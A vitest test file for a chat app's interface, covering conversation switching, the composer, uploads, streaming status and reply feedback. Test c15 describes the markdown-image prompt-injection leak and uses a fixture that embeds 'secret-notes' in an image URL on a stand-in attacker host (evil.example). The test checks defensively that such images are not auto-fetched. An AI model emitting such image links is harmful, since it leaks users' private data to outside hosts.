/* Chat interface bug hunt, 2026-09-23. Each probe states what must hold and was
 * written to fail against the code as it stood, so a pass is a fix. */
import { unsentFiles } from '../src/lib/unsentFiles';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { act, cleanup, fireEvent, render, renderHook, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { PrimnoxFluentProvider } from '@primnox/ui';
import { CrsSocket, api, emptyState, emptyTurn, reduce, type ConversationState, type Turn } from '../src/lib/crs';
import { useChat } from '../src/app/data/useChat';
import { ChatView } from '../src/app/views/ChatView';
import { MarkdownMessage } from '../src/app/MarkdownMessage';

// ── fakes ────────────────────────────────────────────────────────────────────
class FakeWS {
  static OPEN = 1;
  static instances: FakeWS[] = [];
  readyState = 0;
  sent: any[] = [];
  onopen: (() => void) | null = null;
  onmessage: ((m: { data: string }) => void) | null = null;
  onclose: (() => void) | null = null;
  onerror: (() => void) | null = null;
  constructor(public url: string) {
    FakeWS.instances.push(this);
  }
  send(s: string) {
    this.sent.push(JSON.parse(s));
  }
  open() {
    this.readyState = 1;
    this.onopen?.();
  }
  close() {
    this.readyState = 3;
    this.onclose?.();
  }
}

beforeEach(() => {
  FakeWS.instances = [];
  vi.stubGlobal('WebSocket', FakeWS as unknown as typeof WebSocket);
  // Anything a component fetches that a test doesn't care about answers "{}".
  vi.stubGlobal('fetch', vi.fn(async () => new Response('{}', { status: 200, headers: { 'Content-Type': 'application/json' } })));
});

afterEach(() => {
  vi.unstubAllGlobals();
  vi.useRealTimers();
});

const turn = (id: string, over: Partial<Turn> = {}): Turn => ({ ...emptyTurn(id, `question ${id}`, 1_758_600_000_000), ...over });

const chatState = (turns: Turn[], over: Partial<ConversationState> = {}): ConversationState => ({
  ...emptyState(), id: 'c1', turns, connected: true, synced: true, ...over,
});

function renderChat(state: ConversationState, props: Partial<Parameters<typeof ChatView>[0]> = {}) {
  const handlers = {
    onSend: vi.fn(async () => {}),
    onCancel: vi.fn(async () => {}),
    onRetry: vi.fn(async () => {}),
  };
  const view = (s: ConversationState) => (
    <PrimnoxFluentProvider>
      <ChatView
        state={s}
        conversationTitle="Chat"
        {...handlers}
        onOpenSearch={() => {}}
        onOpenMemory={() => {}}
        contextOpen={false}
        onToggleContext={() => {}}
        onResume={() => {}}
        onEndIncognito={() => {}}
        onManageModels={() => {}}
        onRenameConversation={async () => {}}
        onStartIncognito={() => {}}
        onDeleteConversation={() => {}}
        railCollapsed={false}
        onExpandRail={() => {}}
        onOpenToolSettings={() => {}}
        {...props}
      />
    </PrimnoxFluentProvider>
  );
  const utils = render(view(state));
  return { ...utils, ...handlers, rerenderWith: (s: ConversationState) => utils.rerender(view(s)) };
}

const composer = () => screen.getByPlaceholderText(/Ask anything/);

// ── the conversation's own state ─────────────────────────────────────────────
beforeEach(() => unsentFiles.clear());

describe('switching conversations', () => {
  const list = { conversations: [{ id: 'A', title: 'A' }, { id: 'B', title: 'B' }], folders: [] };

  it('c01 — a slow history for the chat left behind cannot replace the one just opened', async () => {
    vi.spyOn(api, 'listConversations').mockResolvedValue(list as never);
    let finishA!: (v: unknown) => void;
    vi.spyOn(api, 'history').mockImplementation((id: string) =>
      id === 'A'
        ? (new Promise((r) => (finishA = r)) as never)
        : (Promise.resolve({ turns: [], head: 5, incognito: false, gone: false }) as never),
    );
    const { result } = renderHook(() => useChat());
    act(() => {
      void result.current.openConversation('A');
    });
    await act(async () => {
      await result.current.openConversation('B');
    });
    await act(async () => finishA({ turns: [turn('old')], head: 4, incognito: false, gone: false }));
    expect(result.current.state.id).toBe('B');
    expect(result.current.state.turns).toEqual([]);
  });

  it('c02 — the socket is told about the chat just opened, not the one before it', async () => {
    vi.spyOn(api, 'listConversations').mockResolvedValue(list as never);
    vi.spyOn(api, 'history').mockResolvedValue({ turns: [], head: 5, incognito: false, gone: false } as never);
    const { result } = renderHook(() => useChat());
    act(() => FakeWS.instances[0].open());
    await act(async () => {
      await result.current.openConversation('A');
    });
    await act(async () => {
      await result.current.openConversation('B');
    });
    const hellos = FakeWS.instances[0].sent.filter((m) => m.type === 'hello');
    // Replay is filtered to the conversations named here; naming the old one
    // loses whatever the new one did in the moment the switch took.
    expect(hellos.at(-1).conversations).toEqual(['B']);
  });

  it('c17 — "New chat" on a chat that is still empty does not make another empty one', async () => {
    vi.spyOn(api, 'listConversations').mockResolvedValue({ conversations: [{ id: 'E', title: 'New Chat', turn_count: 0 }], folders: [] } as never);
    vi.spyOn(api, 'history').mockResolvedValue({ turns: [], head: 5, incognito: false, gone: false } as never);
    const create = vi.spyOn(api, 'createConversation').mockResolvedValue({ id: 'F' } as never);
    const { result } = renderHook(() => useChat());
    await act(async () => {
      await result.current.openConversation('E');
    });
    await act(async () => {
      await result.current.newChat();
    });
    expect(create).not.toHaveBeenCalled();
    expect(result.current.state.id).toBe('E');
  });
});

describe('the socket', () => {
  it('c05 — closing it during a reconnect wait does not bring it back', () => {
    vi.useFakeTimers();
    const socket = new CrsSocket({
      onEvent: () => {}, onStatus: () => {}, getCursor: () => 0, getConversations: () => [], onResyncRequired: () => {},
    });
    socket.connect();
    FakeWS.instances[0].open();
    FakeWS.instances[0].onclose?.();              // the server went away; a retry is scheduled
    socket.close();                               // …and the chat is closed before it fires
    vi.advanceTimersByTime(30_000);
    expect(FakeWS.instances).toHaveLength(1);
  });
});

// ── the transcript ───────────────────────────────────────────────────────────
describe('questions the model asks', () => {
  it('c01q — choosing an answer answers the question, it does not send a new message', async () => {
    const resolve = vi.spyOn(api, 'resolvePermission').mockResolvedValue({ ok: true } as never);
    const t = turn('t1', {
      status: 'awaiting_input',
      questions: [{ id: 'job-9', question: 'Which file did you mean?', options: [{ id: 'a', label: 'notes.md' }], answered: null }],
    });
    const { onSend } = renderChat(chatState([t]));
    await userEvent.click(screen.getByRole('button', { name: 'notes.md' }));
    // The turn is parked on this job id. A new message queues BEHIND it, and
    // the question times out after ten minutes, unanswered.
    expect(resolve).toHaveBeenCalledWith('job-9', 'a');
    expect(onSend).not.toHaveBeenCalled();
  });
});

describe('retrying', () => {
  it('c14 — a failure that was already retried is not offered for retry again', () => {
    const failed = turn('f1', { status: 'failed', error: { code: 'provider', message: 'Timed out.', retryable: true } });
    const again = turn('r1', { status: 'completed', assistantText: 'Done.', retryOf: 'f1' } as Partial<Turn>);
    const failed2 = turn('f2', { status: 'failed', error: { code: 'provider', message: 'Timed out.', retryable: true } });
    const again2 = turn('r2', { status: 'completed', assistantText: 'Done.', retryOf: 'f2' } as Partial<Turn>);
    renderChat(chatState([failed, again, failed2, again2]));
    expect(screen.queryByRole('button', { name: 'Retry' })).not.toBeInTheDocument();
    expect(screen.queryByText(/replies failed/)).not.toBeInTheDocument();
  });
});

describe('stopping', () => {
  it('c09 — Stop stops the reply that is streaming, not only the message queued behind it', async () => {
    const running = turn('t1', { status: 'streaming', assistantText: 'Once upon' });
    const queued = turn('t2', { status: 'queued' });
    const { onCancel } = renderChat(chatState([running, queued]));
    await userEvent.click(screen.getByRole('button', { name: 'Stop' }));
    expect(onCancel).toHaveBeenCalledWith('t1');
  });

  it('c10 — Stop is still there once the person starts typing a follow-up', async () => {
    renderChat(chatState([turn('t1', { status: 'streaming', assistantText: 'Once upon' })]));
    await userEvent.type(composer(), 'and then');
    expect(screen.getByRole('button', { name: 'Stop' })).toBeInTheDocument();
  });
});

describe('the composer', () => {
  it('c07 — Enter that finishes an IME composition does not send', () => {
    const { onSend } = renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    fireEvent.change(composer(), { target: { value: '你好' } });
    fireEvent.keyDown(composer(), { key: 'Enter', isComposing: true, keyCode: 229 });
    expect(onSend).not.toHaveBeenCalled();
  });

  it('says once that a message is begun, with its first letter', async () => {
    const writing = vi.spyOn(api, 'writing').mockResolvedValue(undefined);
    renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    expect(writing).not.toHaveBeenCalled();
    await userEvent.type(composer(), '  hello there');
    expect(writing.mock.calls).toEqual([['c1']]);
  });

  /* A guard, not a bug: suspected (the highlight index outliving a narrowed
     filter), then shown fine — the palette resets it. Kept so it stays true. */
  it('guard — Enter runs the highlighted command even after the list was narrowed', async () => {
    const { onSend } = renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    await userEvent.type(composer(), '/');
    for (let i = 0; i < 4; i++) await userEvent.keyboard('{ArrowDown}');
    await userEvent.type(composer(), 'ex');                  // only "Explain" is left
    await userEvent.keyboard('{Enter}');
    expect(onSend).not.toHaveBeenCalled();
    expect(composer()).toHaveValue('Explain this in detail: ');
  });

  it('c12 — a file that failed to upload is not silently left behind by Send', async () => {
    vi.spyOn(api, 'upload').mockRejectedValue(new Error('File too large.'));
    const { onSend, container } = renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    const input = container.querySelector('input[type=file]') as HTMLInputElement;
    await act(async () => {
      fireEvent.change(input, { target: { files: [new File(['x'], 'report.pdf')] } });
    });
    await screen.findByText(/report\.pdf: File too large/);
    await userEvent.type(composer(), 'see attached{Enter}');
    expect(onSend).not.toHaveBeenCalled();
  });

  it('c19 — taking a file off the message deletes a new upload, never one the Library had', async () => {
    const del = vi.spyOn(api, 'deleteAsset').mockResolvedValue({} as never);
    vi.spyOn(api, 'upload').mockImplementation(((f: File) =>
      Promise.resolve({ id: `asset-${f.name}`, original_name: f.name, deduplicated: f.name === 'old.pdf' })) as never);
    const { container } = renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    const input = container.querySelector('input[type=file]') as HTMLInputElement;
    for (const name of ['old.pdf', 'new.pdf']) {
      await act(async () => {
        fireEvent.change(input, { target: { files: [new File(['x'], name)] } });
      });
      await userEvent.click(await screen.findByRole('button', { name: new RegExp(`remove.*${name.replace('.', '\\.')}`, 'i') }));
    }
    expect(del.mock.calls).toEqual([['asset-new.pdf']]);
  });

  it('c18 — an upload that finishes after switching chats waits in its own chat', async () => {
    let finish!: (v: unknown) => void;
    vi.spyOn(api, 'upload').mockReturnValue(new Promise((r) => (finish = r)) as never);
    const del = vi.spyOn(api, 'deleteAsset').mockResolvedValue({} as never);
    const { container, rerenderWith } = renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    const input = container.querySelector('input[type=file]') as HTMLInputElement;
    await act(async () => {
      fireEvent.change(input, { target: { files: [new File(['x'], 'late.pdf')] } });
    });
    rerenderWith(chatState([turn('t9', { status: 'completed', assistantText: 'Other chat' })], { id: 'c2' }));
    await act(async () => finish({ id: 'asset-late', original_name: 'late.pdf' }));
    expect(screen.queryByText(/late\.pdf/)).not.toBeInTheDocument();
    await act(async () => {
      rerenderWith(chatState([turn('t1', { status: 'completed', assistantText: 'Hi' })]));
    });
    expect(screen.getAllByText(/late\.pdf/).length).toBeGreaterThan(0);
    expect(del).not.toHaveBeenCalled();
  });
});

describe('copying', () => {
  it('c13 — a clipboard that refuses is said, not an unhandled rejection', async () => {
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      value: { writeText: vi.fn(async () => { throw new DOMException('denied', 'NotAllowedError'); }) },
    });
    renderChat(chatState([turn('t1', { status: 'completed', assistantText: 'Hello there' })]));
    await userEvent.click(screen.getByRole('button', { name: 'Copy reply' }));
    expect(await screen.findByText(/couldn.t copy/i)).toBeInTheDocument();
  });
});

describe('while a reply streams', () => {
  it('c11 — finished turns ask for their runs once, not once per token', async () => {
    const executions = vi.spyOn(api, 'executions').mockImplementation(
      () => new Promise((r) => setTimeout(() => r({ executions: [] }), 30)) as never,
    );
    const done = Array.from({ length: 10 }, (_, i) => turn(`d${i}`, { status: 'completed', assistantText: 'ok' }));
    let live = turn('live', { status: 'streaming', assistantText: '' });
    const { rerenderWith } = renderChat(chatState([...done, live]));
    for (let i = 0; i < 8; i++) {
      live = { ...live, assistantText: live.assistantText + 'tok ' };
      rerenderWith(chatState([...done, live]));
      await new Promise((r) => setTimeout(r, 5));
    }
    await new Promise((r) => setTimeout(r, 80));
    expect(executions.mock.calls.length).toBeLessThanOrEqual(10);
  });
});

describe('what a reply may load', () => {
  it('c15 — an image in a reply is not fetched from the internet without a click', () => {
    // The oldest prompt-injection leak: the model is talked into writing
    // ![](https://attacker/?q=<your data>) and the app fetches it by itself.
    const { container } = render(
      <PrimnoxFluentProvider>
        <MarkdownMessage text={'Here you go ![chart](https://evil.example/p.png?q=secret-notes)'} />
      </PrimnoxFluentProvider>,
    );
    expect(container.querySelector('img[src^="https://evil.example"]')).toBeNull();
    expect(screen.getByText(/chart/)).toBeInTheDocument();
  });
});

describe('opening the app', () => {
  it('c20 — lands on the desk, the most recent chat first and not the oldest pin', async () => {
    const { App } = await import('../src/app/App');
    // The app now sits behind the sign-in gate; this is about what opens once in.
    const { makeAccount } = await import('./account-helpers');
    vi.spyOn(api, 'account').mockResolvedValue(makeAccount());
    vi.spyOn(api, 'listConversations').mockResolvedValue({
      conversations: [
        // The server puts pins first, oldest pin on top — so row 0 is not "the most recent".
        { id: 'pinned-reference', title: 'Style guide', turn_count: 2, pinned_at: 1_700_000_000_000, updated_at: 1_700_000_000_000 },
        { id: 'yesterday', title: 'What I was doing', turn_count: 2, pinned_at: null, updated_at: 1_758_600_000_000 },
        { id: 'empty', title: 'New Chat', turn_count: 0, pinned_at: null, updated_at: 1 },
      ],
      folders: [],
    } as never);
    const history = vi.spyOn(api, 'history').mockResolvedValue({ turns: [], head: 1, incognito: false, gone: false } as never);
    render(
      <PrimnoxFluentProvider>
        <App />
      </PrimnoxFluentProvider>,
    );
    await waitFor(() => expect(history).toHaveBeenCalled());
    expect(history.mock.calls[0][0]).toBe('empty');
    const desk = await screen.findByRole('list', { name: 'On your desk' });
    await waitFor(() => expect(desk.querySelector('button')?.textContent).toContain('What I was doing'));
  });
});

describe('a reply before its first word', () => {
  it('c30 — says which stage the turn is in, not a fixed "Thinking…"', () => {
    const now = Date.now();
    renderChat(chatState([
      turn('t1', { status: 'tool_running', createdAt: now }),
      turn('t2', { status: 'queued', createdAt: now }),
    ]));
    expect(screen.getByText('Running a tool…')).toBeInTheDocument();
    // Behind a reply still running, it says what it is waiting for (2.7).
    expect(screen.getByText('Waiting for the reply above…')).toBeInTheDocument();
    expect(screen.queryByText('Thinking…')).not.toBeInTheDocument();
  });

  it('c30b — queued with nothing running above it still says Queued', () => {
    const now = Date.now();
    renderChat(chatState([
      turn('t1', { status: 'completed', createdAt: now }),
      turn('t2', { status: 'queued', createdAt: now }),
    ]));
    expect(screen.getByText('Queued…')).toBeInTheDocument();
    expect(screen.queryByText('Waiting for the reply above…')).not.toBeInTheDocument();
  });

  it('c31 — counts the seconds, so a slow local model does not look hung', () => {
    vi.useFakeTimers({ shouldAdvanceTime: false });
    vi.setSystemTime(1_758_600_000_000);
    renderChat(chatState([turn('t1', { status: 'thinking', createdAt: 1_758_600_000_000 })]));
    expect(screen.getByText('Thinking…')).toBeInTheDocument();
    act(() => { vi.advanceTimersByTime(42_000); });
    expect(screen.getByText('42s')).toBeInTheDocument();
  });
});

describe('waiting for the local model', () => {
  const waiting = (ahead: number) => ({
    event_id: `w${ahead}`, sequence: null, ts: 0, scope: 'conversation' as const,
    conversation_id: 'c1', turn_id: 't2', kind: 'turn.waiting', payload: { ahead },
  });

  it('c32 — a reply waiting for a free slot says so, with the length of the line', () => {
    renderChat(chatState([turn('t1', { status: 'thinking', createdAt: Date.now(), waitingAhead: 2 })]));
    expect(screen.getByText('Waiting for the local model · 2 replies ahead')).toBeInTheDocument();
    expect(screen.queryByText('Thinking…')).not.toBeInTheDocument();
  });

  it('c33 — turn.waiting sets the line, and 0 (sent) clears it', () => {
    let s = chatState([turn('t1', { status: 'streaming' }), turn('t2', { status: 'thinking' })]);
    s = reduce(s, waiting(1));
    expect(s.turns.find(t => t.id === 't2')?.waitingAhead).toBe(1);
    s = reduce(s, waiting(0));
    expect(s.turns.find(t => t.id === 't2')?.waitingAhead).toBe(0);
    renderChat(s);
    expect(screen.queryByText(/Waiting for the local model/)).not.toBeInTheDocument();
  });
});

describe('while the Privacy Mirror reads a long message', () => {
  it('the reply says so, how far it is, and stops saying it when the message has gone', () => {
    const checking = (percent: number | null) => ({
      event_id: `k${percent}`, sequence: null, ts: 0, scope: 'conversation' as const,
      conversation_id: 'c1', turn_id: 't1', kind: 'turn.checking', payload: { percent },
    });
    let s = reduce(chatState([turn('t1', { status: 'thinking', createdAt: Date.now() })]), checking(0));
    s = reduce(s, checking(40));
    const { unmount } = renderChat(s) as unknown as { unmount: () => void };
    expect(screen.getByText('Checking for private details · 40%')).toBeInTheDocument();
    expect(screen.queryByText('Thinking…')).not.toBeInTheDocument();
    unmount?.();
    cleanup();
    s = reduce(s, checking(null));
    expect(s.turns[0]!.checking).toBeUndefined();
    renderChat(s);
    expect(screen.getByText('Thinking…')).toBeInTheDocument();
  });
});

describe('Up recalls the last message (tracker 3.9)', () => {
  const box = () => screen.getByRole('textbox', { name: 'Message' }) as HTMLTextAreaElement;

  it('brings back the newest message in an empty box', () => {
    renderChat(chatState([turn('t1', { status: 'completed', userText: 'first' }), turn('t2', { status: 'completed', userText: 'second one' })]));
    fireEvent.keyDown(box(), { key: 'ArrowUp' });
    expect(box().value).toBe('second one');
  });

  it('leaves typed text alone: Up moves the caret there', () => {
    renderChat(chatState([turn('t1', { status: 'completed', userText: 'first' })]));
    fireEvent.change(box(), { target: { value: 'half typed' } });
    fireEvent.keyDown(box(), { key: 'ArrowUp' });
    expect(box().value).toBe('half typed');
  });

  it('does nothing with Shift or Alt, or in a new chat with nothing sent', () => {
    renderChat(chatState([turn('t1', { status: 'completed', userText: 'first' })]));
    fireEvent.keyDown(box(), { key: 'ArrowUp', shiftKey: true });
    fireEvent.keyDown(box(), { key: 'ArrowUp', altKey: true });
    expect(box().value).toBe('');
  });

  it('Ctrl+Up also brings the last message back (as in Claude)', () => {
    renderChat(chatState([turn('t1', { status: 'completed', userText: 'first' })]));
    fireEvent.keyDown(box(), { key: 'ArrowUp', ctrlKey: true });
    expect(box().value).toBe('first');
  });

  it('skips a blank message and finds the one before it', () => {
    renderChat(chatState([turn('t1', { status: 'completed', userText: 'real' }), turn('t2', { status: 'completed', userText: '   ' })]));
    fireEvent.keyDown(box(), { key: 'ArrowUp' });
    expect(box().value).toBe('real');
  });
});

describe('thumbs on a reply (tracker 1.10)', () => {
  const done = (id: string) => turn(id, { status: 'completed', assistantText: `answer ${id}` });

  it('a thumbs down asks why, offers Try again on the newest reply, and keeps the reason', async () => {
    vi.spyOn(api, 'conversationFeedback').mockResolvedValue({ feedback: {} } as never);
    const save = vi.spyOn(api, 'turnFeedback').mockResolvedValue({ feedback: null } as never);
    renderChat(chatState([done('t1')], { id: 'c1' }));
    fireEvent.click(screen.getByRole('button', { name: 'Bad reply' }));
    expect(await screen.findByText('What was wrong?')).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Try again' })).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Too long' }));
    await waitFor(() => expect(save).toHaveBeenLastCalledWith('t1', -1, 'too_long'));
    expect(screen.queryByText('What was wrong?')).toBeNull();
    expect(screen.getByRole('button', { name: /You disliked this/ })).toHaveAttribute('aria-pressed', 'true');
  });

  it('clicking the same thumb again undoes it', async () => {
    vi.spyOn(api, 'conversationFeedback').mockResolvedValue({ feedback: { t1: { rating: 1, reason: null } } } as never);
    const save = vi.spyOn(api, 'turnFeedback').mockResolvedValue({ feedback: null } as never);
    renderChat(chatState([done('t1')], { id: 'c1' }));
    fireEvent.click(await screen.findByRole('button', { name: /You liked this/ }));
    await waitFor(() => expect(save).toHaveBeenLastCalledWith('t1', null, undefined));
    expect(screen.getByRole('button', { name: 'Good reply' })).toHaveAttribute('aria-pressed', 'false');
  });

  it('a failed save puts the old state back and says so', async () => {
    vi.spyOn(api, 'conversationFeedback').mockResolvedValue({ feedback: {} } as never);
    vi.spyOn(api, 'turnFeedback').mockRejectedValue(new Error('down'));
    renderChat(chatState([done('t1')], { id: 'c1' }));
    fireEvent.click(screen.getByRole('button', { name: 'Good reply' }));
    expect(await screen.findByText("Couldn't save that. Try again.")).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Good reply' })).toHaveAttribute('aria-pressed', 'false');
  });

  it('no thumbs in incognito, on a reply still running, or on a failed one', () => {
    const spy = vi.spyOn(api, 'conversationFeedback').mockResolvedValue({ feedback: {} } as never);
    renderChat(chatState([done('t1')], { id: 'c1', incognito: true }));
    expect(screen.queryByRole('button', { name: 'Good reply' })).toBeNull();
    expect(spy).not.toHaveBeenCalled();
    cleanup();
    renderChat(chatState([turn('t2', { status: 'streaming', assistantText: 'part' }), turn('t3', { status: 'failed', assistantText: 'x' })], { id: 'c1' }));
    expect(screen.queryByRole('button', { name: 'Good reply' })).toBeNull();
  });

  it('Try again is only on the newest reply', async () => {
    vi.spyOn(api, 'conversationFeedback').mockResolvedValue({ feedback: {} } as never);
    vi.spyOn(api, 'turnFeedback').mockResolvedValue({ feedback: null } as never);
    renderChat(chatState([done('t1'), done('t2')], { id: 'c1' }));
    fireEvent.click(screen.getAllByRole('button', { name: 'Bad reply' })[0]);
    expect(await screen.findByText('What was wrong?')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Try again' })).toBeNull();
  });
});
